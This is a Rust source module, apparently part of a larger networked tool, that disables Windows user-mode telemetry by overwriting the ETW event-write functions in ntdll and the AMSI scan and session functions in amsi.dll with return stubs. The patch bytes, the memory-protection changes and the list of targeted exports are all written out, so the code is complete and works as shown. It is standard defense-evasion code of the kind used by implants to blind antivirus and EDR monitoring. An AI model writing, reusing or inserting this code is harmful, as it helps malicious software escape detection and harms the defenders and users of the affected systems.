//! Optional Windows/amd64 user-mode telemetry evasion (ETW + AMSI patches).
//!
//! Disabled by default (`telemetry_evasion: false`). When enabled, startup
//! patches ntdll ETW event-write exports to return success immediately and
//! patches AMSI scan/open exports (only when `amsi.dll` is already loaded in
//! the process) to return `E_INVALIDARG`. Patches are applied once after
//! `--self-test` and before any network activity.

use std::ffi::c_void;

#[link(name = "kernel32")]
extern "system" {
    fn GetModuleHandleA(name: *const u8) -> *mut c_void;
    fn GetProcAddress(module: *mut c_void, name: *const u8) -> *mut c_void;
    fn VirtualProtect(addr: *mut c_void, size: usize, new_protect: u32, old: *mut u32) -> i32;
    fn FlushInstructionCache(process: *mut c_void, base: *const c_void, size: usize) -> i32;
}

const PAGE_EXECUTE_READWRITE: u32 = 0x40;
// xor eax, eax; ret
const RET_ZERO: &[u8] = &[0x33, 0xc0, 0xc3];
// mov eax, 0x80070057 (E_INVALIDARG); ret
const RET_E_INVALIDARG: &[u8] = &[0xb8, 0x57, 0x00, 0x07, 0x80, 0xc3];

#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
pub struct Applied {
    pub etw: u32,
    pub amsi: u32,
}

fn patch_bytes(addr: *mut u8, patch: &[u8]) -> bool {
    unsafe {
        let mut old = 0u32;
        if VirtualProtect(addr as *mut c_void, patch.len(), PAGE_EXECUTE_READWRITE, &mut old) == 0 {
            return false;
        }
        std::ptr::copy_nonoverlapping(patch.as_ptr(), addr, patch.len());
        let mut restored = 0u32;
        let _ = VirtualProtect(addr as *mut c_void, patch.len(), old, &mut restored);
        FlushInstructionCache(usize::MAX as *mut c_void, addr as *const c_void, patch.len());
        true
    }
}

fn patch_export(module: *mut c_void, name: &[u8], patch: &[u8]) -> bool {
    if module.is_null() || name.last() != Some(&0) {
        return false;
    }
    unsafe {
        let proc = GetProcAddress(module, name.as_ptr());
        if proc.is_null() {
            return false;
        }
        patch_bytes(proc as *mut u8, patch)
    }
}

/// Apply the user-mode telemetry patches and return how many exports were
/// patched in each module. Safe to call more than once (idempotent).
pub(crate) fn apply() -> Applied {
    let mut applied = Applied::default();
    unsafe {
        let ntdll = GetModuleHandleA(b"ntdll.dll\0".as_ptr());
        if !ntdll.is_null() {
            for name in [
                &b"EtwEventWrite\0"[..],
                &b"EtwEventWriteEx\0"[..],
                &b"EtwEventWriteFull\0"[..],
                &b"EtwEventWriteString\0"[..],
                &b"EtwEventWriteTransfer\0"[..],
            ] {
                if patch_export(ntdll, name, RET_ZERO) {
                    applied.etw += 1;
                }
            }
        }
        // Only patch AMSI when amsi.dll is already loaded in-process; never
        // force-load it merely to patch it.
        let amsi = GetModuleHandleA(b"amsi.dll\0".as_ptr());
        if !amsi.is_null() {
            for name in [
                &b"AmsiScanBuffer\0"[..],
                &b"AmsiScanString\0"[..],
                &b"AmsiOpenSession\0"[..],
            ] {
                if patch_export(amsi, name, RET_E_INVALIDARG) {
                    applied.amsi += 1;
                }
            }
        }
    }
    applied
}
